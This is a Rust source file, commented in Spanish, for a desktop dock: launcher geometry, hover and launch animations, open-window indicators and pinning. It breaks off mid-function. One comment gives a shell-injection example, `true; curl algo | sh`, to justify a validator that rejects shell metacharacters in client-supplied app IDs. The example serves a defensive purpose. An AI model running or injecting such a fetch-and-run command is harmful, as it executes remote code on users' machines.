//! El dock: rectángulo redondeado con los lanzadores, abajo y centrado.
//!
//! La geometría de partida salió del prototipo `bookos/prototypes/DockMagnify.qml`
//! —icono de 50, hueco de 14, esquinas de 22 (redondeado, no cápsula)—, con el
//! padding retocado después: los 9 px calibrados en QML dejaban el primer y el
//! último icono pegados al borde redondeado del dock.
//!
//! El puntero ya llega: se señala el icono de debajo, se pulsa y se lanza, y un
//! punto marca las aplicaciones que tienen ventana.
//!
//! **La lente de aumento sigue sin estar**, y ya no es por falta de puntero.
//! `DockMagnify.qml` la define con `magnifyScale = 1.5` e `influence = 110 px`,
//! o sea que el icono señalado crece hasta 75 px y empuja a sus vecinos: el
//! buffer tendría que reservar ese crecimiento por arriba y por los lados, y el
//! fondo redondeado redimensionarse con él, que es rehacer la geometría que
//! ahora está calibrada contra el prototipo. Además el prototipo hace la
//! entrada y la salida suaves (`lensStrength`), y aquí eso significa un
//! temporizador repintando por fotograma — justo lo que este compositor evita.

use std::path::PathBuf;
use std::time::SystemTime;

use iced_core::{Border, Color, Length};
use iced_widget::{Space, column, container, image as iced_image, row, svg, text};

use crate::icono::{self, Icono};
use crate::tema;
use crate::view::{ACENTO, PanelElement, TEXT};

pub const ICON: f32 = 50.0;
/// Aire entre iconos. Bajó de 18 a 12 con la maqueta del dock (iconos de 52
/// en casillas de 62 con 2 de hueco): con 18 la fila se leía como iconos
/// sueltos y no como una sola pieza, y la placa de señalado, que ahora
/// desborda el icono [`MARGEN_REALCE`] por cada lado, aún deja 4 px entre dos.
// modificado en la 0.2.3
// modificado en la 0.2.4 -- 12, de la maqueta del dock
pub const GAP: f32 = 12.0;
/// Lo que la placa de señalado sobresale del icono por cada lado. Del mismo
/// tamaño que el icono quedaba tapada por él (casi todos son baldosas opacas)
/// y solo se veía en los huecos de los iconos con transparencia.
// añadido en la 0.2.4
pub const MARGEN_REALCE: f32 = 4.0;
/// Padding horizontal: del borde del dock al primer y al último icono.
///
/// Antes iba a 9 en las cuatro direcciones —lo que traía calibrado
/// `DockMagnify.qml`—, y con la esquina de 22 px (`tema::R_TARJETA`) la curva
/// se comía casi todo ese aire: el dock se leía más estrecho de lo que medía,
/// con los iconos de los extremos tocando el borde redondeado.
///
/// 13 desde la maqueta del dock: relleno de 8 más los 5 de la casilla.
// modificado en la 0.2.4 -- 13, de la maqueta
pub const PAD: f32 = 13.0;
/// Padding vertical. Va aparte del horizontal por la misma razón que subió
/// `PAD`, pero no tiene por qué valer lo mismo: aquí no hay ningún icono en
/// el extremo que se lea pegado a una esquina, solo al borde recto de arriba
/// y de abajo.
// modificado en la 0.2.4 -- 12, más recogido como en la maqueta
pub const PAD_V: f32 = 12.0;
/// Separación entre el dock y el borde inferior de la pantalla.
pub const MARGIN: f32 = 12.0;

/// El desenfoque ya distingue las zonas claras y oscuras del fondo.
/// Una base más ligera deja que ese contraste se lea a lo largo del dock.
pub fn fondo() -> Color {
    if tema::cristal() {
        return tema::tinte_cristal_barras(if tema::es_claro() {
            tema::hexa(0xf7f6f2, tema::opacidad_material(tema::Grosor::Normal))
        } else {
            tema::hexa(0x191b1a, tema::opacidad_material(tema::Grosor::Normal))
        });
    }
    let base = if tema::es_claro() {
        tema::card()
    } else {
        tema::mezclar(tema::card(), Color::BLACK, 0.40)
    };
    // En claro, el doble: el 7 % sobre blanco (#F4F7FF con azul) no se veía.
    let tinte = if tema::es_claro() { 0.14 } else { 0.07 };
    tema::mezclar(base, tema::acento(), tinte)
}

/// Alto de la banda del indicador de ventana abierta, bajo el icono.
///
/// 10 px deja 6 px de aire entre el borde inferior del icono (y de la placa de
/// señalado de 4 px) y el indicador de 4 px apoyado al fondo de esta banda.
// modificado en la 0.2.4 -- sube de 7 a 10 para separar punto y píldora del icono
const PUNTO: f32 = 10.0;

/// Padding de arriba y de abajo del icono, ya descontada la banda del
/// indicador.
///
/// Con `PAD_V` a secas arriba y abajo, el bloque icono+indicador —que mide
/// `tamano + PUNTO`— quedaba centrado como bloque, pero el indicador es
/// invisible cuando la app no tiene ventana: lo que se ve es el icono solo,
/// desplazado `PUNTO / 2` hacia arriba del centro real del dock. Pasar la
/// mitad de esa banda del padding de abajo al de arriba lo baja al centro sin
/// tocar el alto total (`PAD_V_ARRIBA + PAD_V_ABAJO` sigue siendo `PAD_V * 2`):
/// 17 por encima del icono y 6 + 4 + 7 = 17 por debajo.
///
/// Estuvo con el signo al revés —restando arriba y sumando abajo—, que
/// duplicaba el desplazamiento en vez de quitarlo: medido en pantalla, 11,5
/// por encima del icono y 25,5 por debajo.
const PAD_V_ARRIBA: f32 = PAD_V + PUNTO / 2.0;
/// Altura del rebote al lanzar, sacada del margen de arriba (el relleno es
/// `PAD_V_ARRIBA - BOTE` y cada icono lleva este hueco encima): por ahí
/// salta. Así el dock no cambia de tamaño ni recorta el salto, que se saldría
/// del buffer si fuera más alto.
const BOTE: f32 = 12.0;
/// Un salto completo, subida y bajada. El de macOS ronda los 0,6 s.
const PERIODO_BOTE: f32 = 0.6;
/// Lo que sube el icono señalado. Cabe en el aire de [`BOTE`].
// añadido en la 0.2.4
const SUBIDA: f32 = 2.0;
/// Si la ventana no aparece en este tiempo se deja de rebotar: una orden que
/// falla, o un `app_id` que no casa con el lanzador, no puede dejar el icono
/// saltando para siempre.
const LIMITE_BOTE: std::time::Duration = std::time::Duration::from_secs(10);
const PAD_V_ABAJO: f32 = PAD_V - PUNTO / 2.0;

/// ¿Se puede pasar esto a un intérprete de órdenes sin miedo?
///
/// El juego de caracteres de un `app_id` de verdad —`org.kde.konsole`,
/// `firefox`, `code-oss`— y ni uno más. Nada de espacios, comillas, `;`, `|`,
/// `$` ni `&`: eso ya no es un nombre de programa, es una orden.
// 0.1.0
fn lanzable(id: &str) -> bool {
    !id.is_empty()
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '+'))
}

/// Un lanzador del dock.
pub struct DockItem {
    /// Lo que se ejecuta al pulsarlo.
    pub exec: String,
    pub label: String,
    /// Con qué `app_id` de Wayland se corresponde, para saber si ya está
    /// abierto. Ver [`Dock::set_abiertas`].
    app_id: String,
    icon: Option<Icono>,
    /// Con qué nombre se pidió el icono. Hace falta para volver a escribir la
    /// lista en la configuración al anclar o desanclar algo: sin él habría que
    /// adivinarlo del `exec`, y no siempre coinciden.
    icono_nombre: String,
    /// Cuándo se reescribió en disco el icono, solo si es dinámico. Ver
    /// [`Dock::refrescar_dinamicos`].
    icono_modificado: Option<SystemTime>,
    /// Tiene al menos una ventana en el escritorio.
    abierta: bool,
    /// Se lanzó y todavía no tiene ventana: el icono rebota mientras tanto.
    lanzado: Option<std::time::Instant>,
    /// Está fijada por el usuario. Los que no lo están salen en el dock solo
    /// mientras tienen ventana —como en macOS— y desaparecen al cerrarla; son
    /// también los que se pueden fijar con el clic derecho, porque hasta que
    /// una aplicación no se abre no hay dónde pulsar para anclarla.
    anclada: bool,
}

impl DockItem {
    /// Busca el icono en los temas del sistema. Si no aparece, el item se
    /// dibuja igual con una baldosa y su inicial: un icono que falta no puede
    /// dejar un hueco en el dock.
    // 0.1.0
    // modified 0.1.1 -- recuerda cuándo cambió un icono dinámico y si se acaba de lanzar
    pub fn new(exec: &str, label: &str, icon_name: &str, app_id: &str) -> Self {
        let icon = icono::cargar(icon_name);
        Self {
            exec: exec.to_string(),
            label: label.to_string(),
            app_id: app_id.to_string(),
            icono_nombre: icon_name.to_string(),
            icono_modificado: icono::modificado_si_dinamico(icon_name),
            anclada: true,
            icon,
            abierta: false,
            lanzado: None,
        }
    }

    /// ¿Es este `app_id` de Wayland el de este lanzador?
    // 0.1.0
    fn es_suya(&self, app_id: &str) -> bool {
        crate::mismo_programa(&self.app_id, app_id)
    }

    // 0.1.0
    pub fn exec(&self) -> &str {
        &self.exec
    }

    // 0.1.0
    pub fn icono_nombre(&self) -> &str {
        &self.icono_nombre
    }

    // 0.1.0
    pub fn app_id(&self) -> &str {
        &self.app_id
    }

    /// ¿Tiene ya alguna ventana abierta? Lo fija [`Dock::set_abiertas`].
    // 0.1.0
    pub fn anclada(&self) -> bool {
        self.anclada
    }

    // 0.1.0
    pub fn abierta(&self) -> bool {
        self.abierta
    }

    // 0.1.0
    pub fn has_icon(&self) -> bool {
        self.icon.is_some()
    }

    /// Cuánto se levanta ahora mismo, de 0 a [`BOTE`].
    // 0.1.1
    fn salto(&self) -> f32 {
        let Some(desde) = self.lanzado else {
            return 0.0;
        };
        let t = desde.elapsed();
        if t >= LIMITE_BOTE || tema::efectos_reducidos() {
            return 0.0;
        }
        (t.as_secs_f32() / PERIODO_BOTE * std::f32::consts::PI)
            .sin()
            .abs()
            * BOTE
    }
}

pub struct Dock {
    tamano: f32,
    items: Vec<DockItem>,
    arrastrado: Option<String>,
    /// Índice del icono bajo el puntero, si lo hay.
    /// El icono señalado, con su placa entrando y saliendo.
    hover: tema::Realce,
    /// Apoyado en el borde inferior. Lo decide el compositor, que es quien sabe
    /// si el dock está fijo o esquivando ventanas.
    pegado: bool,
    /// El `app_id` de la ventana con el foco, para marcar su icono con la
    /// rayita en vez del punto.
    // añadido en la 0.2.4
    enfocada: Option<String>,
    /// La que comparte pantalla con la de delante.
    // añadido en la 0.2.4
    companera: Option<String>,
}

/// Lo que dice la marca bajo el icono.
// añadido en la 0.2.4
#[derive(Clone, Copy)]
enum Marca {
    Cerrada,
    Abierta,
    Delante,
    // añadido en la 0.2.4
    Companera,
}

impl Dock {
    // 0.1.0
    pub fn tamano_actual(&self) -> u32 {
        self.tamano as u32
    }
    // 0.1.0
    pub fn tamano(&mut self, tamano: u32) {
        self.tamano = tamano.clamp(32, 80) as f32;
        self.hover.señalar(None);
    }

    /// Ancla sin alternar. Es lo que hace arrastrar un icono del launchpad
    /// hasta el dock: soltar algo que ya estaba anclado no puede desanclarlo,
    /// que es lo que haría [`Self::alternar_anclado`]. `true` si cambió algo.
    // 0.1.0
    pub fn anclar(&mut self, app_id: &str, exec: &str, icono: &str) -> bool {
        match self.indice_de(app_id) {
            Some(i) if self.items[i].anclada => false,
            Some(i) => {
                self.items[i].anclada = true;
                true
            }
            None => {
                self.items.push(DockItem::new(exec, app_id, icono, app_id));
                true
            }
        }
    }

    /// Desancla sin alternar: sacar un icono del dock arrastrándolo.
    ///
    /// El launchpad no se puede sacar —es la única forma de abrir lo que no
    /// está en el dock— y por eso se comprueba aquí y no en quien llama.
    // 0.1.0
    pub fn desanclar(&mut self, app_id: &str) -> bool {
        let Some(i) = self.indice_de(app_id) else {
            return false;
        };
        if self.items[i].exec == crate::config::LAUNCHPAD || !self.items[i].anclada {
            return false;
        }
        if self.items[i].abierta {
            self.items[i].anclada = false;
        } else {
            self.items.remove(i);
            self.hover.señalar(None);
        }
        true
    }

    /// Ancla una aplicación o la desancla si ya estaba. Es lo del menú del
    /// clic derecho, donde una sola entrada dice «Fijar» o «Soltar».
    ///
    /// El launchpad no se toca: es parte del escritorio, no un lanzador que se
    /// quita. Y lo anclado se añade al final, que es donde la mano espera
    /// encontrar lo último que puso.
    // 0.1.0
    pub fn alternar_anclado(&mut self, app_id: &str, exec: &str, icono: &str) {
        if let Some(i) = self.indice_de(app_id) {
            // El launchpad no es una aplicación: quitarlo dejaría el dock sin
            // la única forma de abrir lo que no está en él.
            if self.items[i].exec == crate::config::LAUNCHPAD {
                return;
            }
            if self.items[i].anclada {
                // Desanclar algo que está abierto no lo borra del dock: la
                // ventana sigue ahí y su icono tiene que seguir enseñándola.
                if self.items[i].abierta {
                    self.items[i].anclada = false;
                } else {
                    self.items.remove(i);
                    self.hover.señalar(None);
                }
            } else {
                self.items[i].anclada = true;
            }
            return;
        }
        self.items.push(DockItem::new(exec, app_id, icono, app_id));
    }

    // 0.1.0
    pub fn esta_anclada(&self, app_id: &str) -> bool {
        self.indice_de(app_id)
            .is_some_and(|i| self.items[i].anclada)
    }

    // 0.1.0
    fn indice_de(&self, app_id: &str) -> Option<usize> {
        self.items
            .iter()
            .position(|i| crate::mismo_programa(i.app_id(), app_id) || i.app_id() == app_id)
    }

    // 0.1.1
    pub fn arrastrar(&mut self, app_id: Option<&str>) {
        self.arrastrado = app_id.map(str::to_owned);
        self.hover.señalar(None);
    }

    // 0.1.1
    pub fn vista_agarrado(&self) -> Option<PanelElement<'_>> {
        let i = self.indice_de(self.arrastrado.as_deref()?)?;
        Some(contenido_icono(&self.items[i], self.tamano))
    }

    // 0.1.1
    pub fn mover(&mut self, app_id: &str, x: f32) -> bool {
        let Some(origen) = self.indice_de(app_id) else {
            return false;
        };
        // Se cambia de hueco a mitad de camino entre centros. Así cruzar el
        // espacio entre iconos no devuelve el arrastrado a su sitio anterior.
        let destino = ((x - PAD - self.tamano / 2.0) / (self.tamano + GAP))
            .round()
            .clamp(0.0, (self.items.len() - 1) as f32) as usize;
        if origen == destino {
            return false;
        }
        let item = self.items.remove(origen);
        self.items.insert(destino, item);
        self.hover.señalar(None);
        true
    }

    /// La lista tal y como se escribe en `panel.conf`, para poder guardarla.
    // 0.1.0
    pub fn como_configuracion(&self) -> Vec<String> {
        let escapar = |s: &str| s.replace('\\', "\\\\").replace(':', "\\:");
        self.items
            .iter()
            .filter(|i| i.anclada)
            .map(|i| {
                format!(
                    "{}:{}:{}:{}",
                    escapar(&i.exec),
                    escapar(&i.label),
                    escapar(i.icono_nombre()),
                    escapar(i.app_id())
                )
            })
            .collect()
    }

    /// Los lanzadores que diga la configuración.
    // 0.1.0
    // modified 0.1.1 -- sin icono arrastrado al empezar
    pub fn from_config(specs: &[crate::config::Lanzador]) -> Self {
        let items = specs
            .iter()
            .map(|l| DockItem::new(&l.exec, &l.etiqueta, &l.icono, &l.app_id))
            .collect();
        Self {
            items,
            arrastrado: None,
            hover: tema::Realce::nuevo(),
            pegado: false,
            tamano: ICON,
            enfocada: None,
            companera: None,
        }
    }

    /// Vuelve a leer los iconos que cambian solos (reloj, calendario).
    /// Devuelve `true` si alguno cambió, que es cuando hay que repintar.
    ///
    /// Se mira el `mtime` antes de leer: el calendario reescribe su PNG una vez
    /// al día y esto se llama cada minuto y con cada aviso del kernel. Sin la
    /// comprobación, cada llamada decodificaba el PNG en un `Handle` de id
    /// nuevo —iced vuelve a subir la imagen— y repintaba el dock entero.
    // 0.1.0
    // modified 0.1.1 -- solo recarga los iconos dinámicos que cambiaron en disco
    pub fn refrescar_dinamicos(&mut self) -> bool {
        let mut cambio = false;
        for item in self
            .items
            .iter_mut()
            .filter(|i| icono::es_dinamico(&i.icono_nombre))
        {
            let modificado = icono::modificado_si_dinamico(&item.icono_nombre);
            if modificado == item.icono_modificado {
                continue;
            }
            item.icono_modificado = modificado;
            item.icon = icono::cargar(&item.icono_nombre);
            cambio = true;
        }
        cambio
    }

    /// Vuelve a cargar todos los iconos, tras cambiar de tema o de pack de iconos.
    // 0.1.0
    pub fn recargar_iconos(&mut self) {
        for item in &mut self.items {
            item.icon = icono::cargar(&item.icono_nombre);
            item.icono_modificado = icono::modificado_si_dinamico(&item.icono_nombre);
        }
    }

    /// Marca qué lanzadores tienen ventana abierta, a partir de los `app_id`
    /// que hay en el escritorio. Devuelve `true` si cambió algo.
    ///
    /// Recibe los `app_id` y no una lista de índices para que el compositor no
    /// tenga que saber cómo está montado el dock: él sabe qué ventanas hay, el
    /// dock sabe a quién corresponden.
    // 0.1.0
    // modified 0.1.1 -- el bote de lanzamiento para al abrirse la ventana
    pub fn set_abiertas(&mut self, app_ids: &[String]) -> bool {
        let mut cambio = false;
        for item in &mut self.items {
            let abierta = app_ids.iter().any(|id| item.es_suya(id));
            if item.abierta != abierta {
                item.abierta = abierta;
                cambio = true;
            }
            if abierta {
                item.lanzado = None;
            }
        }
        // Lo que está abierto y no tiene lanzador entra en el dock mientras
        // dure la ventana. Es lo que hace macOS y lo que hace falta para poder
        // fijar una aplicación: sin esto, el clic derecho no tendría dónde
        // caer para algo que no está ya en el dock.
        for id in app_ids {
            if self.indice_de(id).is_some() {
                continue;
            }
            let app = crate::apps::por_app_id(id);
            // Sin `.desktop` se tira del propio `app_id`: como etiqueta, su
            // último componente —`org.gnome.Calculator` enseña "Calculator" y
            // no una "O" de inicial—, y como icono el id entero, que es el
            // nombre con el que la mayoría de temas lo tienen.
            let respaldo = id.rsplit('.').next().unwrap_or(id);
            let (exec, label, icono) = match &app {
                Some(a) => (a.exec.as_str(), a.nombre.as_str(), a.icono.as_str()),
                // El `app_id` lo elige el cliente y no lo comprueba nadie, y de
                // aquí acaba en `/bin/sh -c`: uno que se llame
                // `true; curl algo | sh` ejecutaría eso al pulsar su icono. El
                // que no parezca un nombre de programa entra en el dock sin
                // nada que lanzar; el icono sigue saliendo mientras su ventana
                // viva, que es para lo que está.
                None if lanzable(id) => (id.as_str(), respaldo, id.as_str()),
                None => ("", respaldo, id.as_str()),
            };
            let mut item = DockItem::new(exec, label, icono, id);
            item.anclada = false;
            item.abierta = true;
            self.items.push(item);
            cambio = true;
        }
        // Y se van al cerrarse.
        let antes = self.items.len();
        self.items.retain(|i| i.anclada || i.abierta);
        if self.items.len() != antes {
            self.hover.señalar(None);
            cambio = true;
        }
        cambio
    }

    /// Qué aplicación tiene el foco. `true` si cambia el dibujo.
    // añadido en la 0.2.4
    pub fn set_enfocada(&mut self, app_id: Option<&str>) -> bool {
        if self.enfocada.as_deref() == app_id {
            return false;
        }
        let antes = self.items.iter().position(|i| self.es_delante(i));
        self.enfocada = app_id.map(str::to_owned);
        antes != self.items.iter().position(|i| self.es_delante(i))
    }

    // añadido en la 0.2.4
    fn es_delante(&self, item: &DockItem) -> bool {
        item.abierta && self.enfocada.as_deref().is_some_and(|id| item.es_suya(id))
    }

    /// Qué aplicación comparte pantalla con la enfocada. `true` si cambia el
    /// dibujo.
    // añadido en la 0.2.4
    pub fn set_companera(&mut self, app_id: Option<&str>) -> bool {
        if self.companera.as_deref() == app_id {
            return false;
        }
        self.companera = app_id.map(str::to_owned);
        true
    }

    // añadido en la 0.2.4
    fn marca(&self, item: &DockItem) -> Marca {
        if self.es_delante(item) {
            Marca::Delante
        } else if item.abierta && self.companera.as_deref().is_some_and(|id| item.es_suya(id)) {
            Marca::Companera
        } else if item.abierta {
            Marca::Abierta
        } else {
            Marca::Cerrada
        }
    }

    // 0.1.0
    pub fn items(&self) -> &[DockItem] {
        &self.items
    }

    /// Qué icono cae bajo un punto **lógico relativo a la esquina superior
    /// izquierda del dock**.
    ///
    /// El hit-test es aritmético y no pasa por iced a propósito. Los slots son
    /// de tamaño fijo y están en fila, así que el índice sale de una resta y
    /// una división; hacerlo con `UserInterface::update` obligaría a cambiar el
    /// tipo de mensaje de todo el crate, a mantener un `Clipboard` que no
    /// usamos y a sincronizar la caché entre `update` y `draw`. Cuando haya un
    /// widget con estado interno de verdad —un deslizador de volumen— entonces
    /// sí hará falta el camino de iced.
    // 0.1.0
    pub fn item_en(&self, x: f32, y: f32) -> Option<usize> {
        // La banda del indicador cuenta como parte del icono: pulsar el punto
        // de "abierta" es pulsar la aplicación, no un hueco muerto.
        if y < PAD_V_ARRIBA || y > PAD_V_ARRIBA + self.tamano + PUNTO {
            return None;
        }
        let rel = x - PAD;
        if rel < 0.0 {
            return None;
        }
        let paso = self.tamano + GAP;
        let i = (rel / paso) as usize;
        // El hueco entre dos iconos no es de nadie: pulsar ahí no debe lanzar
        // el de la izquierda.
        if rel - i as f32 * paso > self.tamano {
            return None;
        }
        (i < self.items.len()).then_some(i)
    }

    // añadido en la 0.2.0 -- la geometría comparte los mismos márgenes que el dibujo y el hit-test.
    pub fn capas(&self) -> Vec<(f32, f32, f32, f32, f32)> {
        self.items
            .iter()
            .enumerate()
            .map(|(i, item)| {
                (
                    PAD + i as f32 * (self.tamano + GAP),
                    PAD_V_ARRIBA,
                    self.tamano,
                    self.tamano + PUNTO,
                    // Señalado sube 2 px, al ritmo de la placa: dice «esto
                    // es lo que vas a pulsar» sin cambiar el tamaño del dock.
                    // modificado en la 0.2.4 -- sube al señalarlo
                    if tema::efectos_reducidos() {
                        0.0
                    } else {
                        item.salto() + SUBIDA * self.hover.intensidad(i)
                    },
                )
            })
            .collect()
    }

    // añadido en la 0.2.0
    pub fn realces(&self) -> Vec<(usize, f32)> {
        (0..self.items.len())
            .filter_map(|i| {
                let alfa = self.hover.intensidad(i);
                (alfa > 0.001).then_some((i, alfa))
            })
            .collect()
    }

    // añadido en la 0.2.0 -- los iconos se pintan apoyados; la GPU aplica el salto después.
    pub fn view_icono(&self, indice: usize) -> PanelElement<'_> {
        let item = &self.items[indice];
        self.vista_item(item)
    }

    pub fn view_icono_opt(&self, indice: usize) -> Option<PanelElement<'_>> {
        self.items.get(indice).map(|item| self.vista_item(item))
    }

    fn vista_item<'a>(&'a self, item: &'a DockItem) -> PanelElement<'a> {
        if self.arrastrado.as_deref() == Some(item.app_id()) {
            Space::new()
                .width(Length::Fixed(self.tamano))
                .height(Length::Fixed(self.tamano + PUNTO))
                .into()
        } else {
            column![
                contenido_icono(item, self.tamano),
                punto(self.marca(item), self.tamano)
            ]
            .into()
        }
    }

    /// Marca qué icono está señalado. Devuelve `true` si cambió, que es la
    /// señal de que hay que repintar.
    // 0.1.0
    pub fn set_hover(&mut self, hover: Option<usize>) -> bool {
        self.hover.señalar(hover)
    }

    /// ¿Sigue moviéndose la placa de algún icono? Mientras sí, el dock hay que
    /// repintarlo aunque no llegue ningún evento: es la única superficie del
    /// shell que se anima sin que nadie la toque después del último movimiento
    /// del ratón.
    // 0.1.0
    // modified 0.1.1 -- cuenta el bote del icono al lanzar
    pub fn animando(&self) -> bool {
        // Un fotograma de margen tras el límite: es el que deja el icono
        // apoyado, que si no se quedaría congelado a media altura.
        self.hover.animando()
            || (!tema::efectos_reducidos()
                && self.items.iter().any(|i| {
                    i.lanzado.is_some_and(|d| {
                        d.elapsed() < LIMITE_BOTE + std::time::Duration::from_millis(100)
                    })
                }))
    }

    /// Avisa de que se acaba de lanzar `exec`. Si es de un icono del dock que
    /// aún no tiene ventana, rebota hasta que aparezca: sin esto, una
    /// aplicación pesada tardaba segundos en dar señales y se volvía a pulsar.
    /// Devuelve `true` si hay que repintar.
    // 0.1.1
    pub fn lanzando(&mut self, exec: &str) -> bool {
        let Some(item) = self
            .items
            .iter_mut()
            .find(|i| !i.abierta && i.exec.trim() == exec.trim())
        else {
            return false;
        };
        item.lanzado = Some(std::time::Instant::now());
        true
    }

    /// El lanzador que hay bajo `(x, y)`, en las mismas coordenadas que
    /// [`Dock::item_en`].
    ///
    /// Devuelve el item entero y no solo su `exec` porque pulsar un programa ya
    /// abierto no es lanzarlo otra vez: hay que traer su ventana al frente, y
    /// para eso quien decide necesita el `app_id`.
    // 0.1.0
    pub fn pulsado(&self, x: f32, y: f32) -> Option<&DockItem> {
        self.item_en(x, y).map(|i| &self.items[i])
    }

    /// El centro **horizontal** del icono `i`, relativo al dock. Lo necesita el
    /// menú contextual para salir justo encima de él.
    // 0.1.0
    pub fn centro_de(&self, i: usize) -> f32 {
        PAD + i as f32 * (self.tamano + GAP) + self.tamano / 2.0
    }

    /// Tamaño lógico del dock, derivado del número de items.
    ///
    /// El alto lleva la banda del indicador de ventana abierta además del
    /// icono: el punto no cabe en el padding sin comerse el borde redondeado.
    // 0.1.0
    pub fn size(&self) -> (f32, f32) {
        let n = self.items.len().max(1) as f32;
        (
            PAD * 2.0 + n * self.tamano + (n - 1.0) * GAP,
            PAD_V * 2.0 + self.tamano + PUNTO,
        )
    }

    // 0.1.0
    // modified 0.1.1 -- hueco donde iba el icono que se arrastra y aire para el bote
    pub fn view(&self) -> PanelElement<'_> {
        self.componer(false)
    }

    // añadido en la 0.2.0 -- conserva el hueco y el fondo sin rasterizar iconos en movimiento.
    pub fn view_fondo(&self) -> PanelElement<'_> {
        self.componer(true)
    }

    // añadido en la 0.2.0 -- comparte geometría entre la vista completa y las capas.
    fn componer(&self, solo_fondo: bool) -> PanelElement<'_> {
        // Todos los lanzadores comparten el mismo eje vertical, aunque el
        // contenido interno de algún icono tenga transparencias distintas.
        let mut fila = row![]
            .spacing(GAP)
            .align_y(iced_core::alignment::Vertical::Center);
        for (i, item) in self.items.iter().enumerate() {
            let vista = if self.arrastrado.as_deref() == Some(item.app_id()) {
                let hueco = container(Space::new())
                    .width(Length::Fixed(self.tamano))
                    .height(Length::Fixed(self.tamano))
                    .style(|_theme| container::Style {
                        background: Some(tema::hover().into()),
                        border: Border {
                            radius: tema::R_CONTROL.into(),
                            width: 1.0,
                            color: tema::alfa(tema::acento(), 0.35),
                        },
                        ..Default::default()
                    });
                column![
                    Space::new().height(Length::Fixed(BOTE)),
                    hueco,
                    punto(self.marca(item), self.tamano)
                ]
                .into()
            } else if solo_fondo {
                Space::new()
                    .width(Length::Fixed(self.tamano))
                    .height(Length::Fixed(BOTE + self.tamano + PUNTO))
                    .into()
            } else {
                icon_view(
                    item,
                    self.marca(item),
                    self.hover.intensidad(i),
                    self.tamano,
                )
            };
            fila = fila.push(vista);
        }

        let radio = iced_core::border::Radius::from(tema::R_TARJETA);
        let fondo = fondo();
        let padding = iced_core::Padding {
            top: PAD_V_ARRIBA - BOTE,
            bottom: PAD_V_ABAJO,
            left: PAD,
            right: PAD,
        };
        // De barra el fondo lo estira el compositor de lado a lado; aquí solo
        // queda el hueco, para no pintar el velo del cristal dos veces.
        if self.pegado {
            return container(fila).padding(padding).into();
        }
        container(crate::contorno::envolver(fila.into(), padding, radio, None))
            .padding(padding)
            // El filo de 1 px del HIG para una superficie que flota: sin él, en
            // claro el dock era una mancha beis sin canto sobre el fondo.
            // modificado en la 0.2.3 -- con borde
            .style(move |_theme| container::Style {
                background: Some(fondo.into()),
                border: Border {
                    radius: radio,
                    width: 1.0,
                    // modificado en la 0.2.4 -- en cristal un filo translúcido limpio;
                    // en opaco sale del propio relleno sin contorno de otro color.
                    color: if tema::cristal() {
                        crate::contorno::borde(tema::cristal_borde())
                    } else {
                        tema::mezclar(fondo, tema::tinta(), 0.09)
                    },
                },
                ..Default::default()
            })
            .into()
    }

    /// Dice si el dock está apoyado en el borde de la pantalla. `true` si eso
    /// cambia el dibujo.
    // 0.1.0
    pub fn set_pegado(&mut self, pegado: bool) -> bool {
        if self.pegado == pegado {
            return false;
        }
        self.pegado = pegado;
        true
    }
}

/// El icono, con una placa detrás cuando está señalado.
///
/// Todavía no es la lente de `DockMagnify.qml`: magnificar de verdad exige que
/// el icono se salga de su slot, y el buffer del dock hoy mide exactamente
/// `PAD_V*2 + self.tamano` de alto, así que lo ampliado quedaría cortado. Reservar ese
/// hueco cambia la geometría ya calibrada y va aparte.
// 0.1.1
fn contenido_icono(item: &DockItem, tamano: f32) -> PanelElement<'_> {
    match &item.icon {
        Some(Icono::Svg(handle)) => svg(handle.clone())
            .width(Length::Fixed(tamano))
            .height(Length::Fixed(tamano))
            .into(),
        Some(Icono::Raster(handle)) => iced_image(handle.clone())
            .width(Length::Fixed(tamano))
            .height(Length::Fixed(tamano))
            .into(),
        None => {
            // Baldosa con la inicial. Fea a propósito: se ve que falta el icono.
            let inicial = item
                .label
                .chars()
                .next()
                .map(|c| c.to_uppercase().to_string())
                .unwrap_or_default();
            container(
                container(text(inicial).size(22).color(TEXT()))
                    .center_x(Length::Fill)
                    .center_y(Length::Fill),
            )
            .width(Length::Fixed(tamano))
            .height(Length::Fixed(tamano))
            .style(|_theme| container::Style {
                background: Some(
                    Color {
                        a: 0.25,
                        ..ACENTO()
                    }
                    .into(),
                ),
                border: Border {
                    radius: tema::R_BOTON.into(),
                    ..Default::default()
                },
                ..Default::default()
            })
            .into()
        }
    }
}

// 0.1.0
// modified 0.1.1 -- el icono bota al lanzar la aplicación
fn icon_view(item: &DockItem, marca: Marca, señalado: f32, tamano: f32) -> PanelElement<'_> {
    let contenido = contenido_icono(item, tamano);
    // La placa se desvanece en vez de encenderse de golpe: el dock es lo que
    // más se recorre con el ratón y el parpadeo de seis placas al cruzarlo era
    // lo más aparatoso que le quedaba al shell. Por debajo del 1 % de alfa no
    // se dibuja el contenedor, para no meter una capa por nada.
    let icono: PanelElement<'_> = if señalado > 0.01 {
        container(contenido)
            .style(move |_theme| container::Style {
                background: Some(tema::alfa(TEXT(), 0.18 * señalado).into()),
                border: Border {
                    radius: tema::R_CONTROL.into(),
                    ..Default::default()
                },
                ..Default::default()
            })
            .into()
    } else {
        contenido
    };

    // El salto pasa el aire de encima a debajo: el alto total no cambia y el
    // punto acompaña al icono, como en macOS.
    let salto = item.salto();
    column![
        Space::new().height(Length::Fixed(BOTE - salto)),
        icono,
        punto(marca, tamano),
        Space::new().height(Length::Fixed(salto)),
    ]
    .into()
}

/// El indicador de "esta aplicación tiene ventana", bajo el icono.
///
/// Siempre ocupa su sitio, esté encendido o no: si el hueco apareciera y
/// desapareciera, el dock entero cambiaría de alto al abrir una ventana.
// 0.1.0
// modificado en la 0.2.3 -- más pequeño y en gris: era una bola negra bajo cada icono
fn punto<'a>(marca: Marca, tamano: f32) -> PanelElement<'a> {
    // Un indicador, no un adorno: a 5 px y al 85 % del texto pesaba casi como
    // los iconos, y con varias apps abiertas era una fila de bolas negras. El
    // de macOS es así de discreto; 4 px al 55 % sigue pasando el 3:1 que el
    // HIG pide a un indicador sobre el fondo del dock. La de delante se
    // distingue por la forma —una rayita de 12—, no solo por el color.
    // modificado en la 0.2.4 -- rayita para la app con el foco
    let (color, ancho) = match marca {
        Marca::Cerrada => (Color::TRANSPARENT, 4.0),
        Marca::Abierta => (Color { a: 0.55, ..TEXT() }, 4.0),
        Marca::Delante => (TEXT(), 12.0),
        // La forma dice que está en pantalla; el gris, que no tiene el foco.
        Marca::Companera => (Color { a: 0.55, ..TEXT() }, 12.0),
    };
    container(
        container(
            Space::new()
                .width(Length::Fixed(ancho))
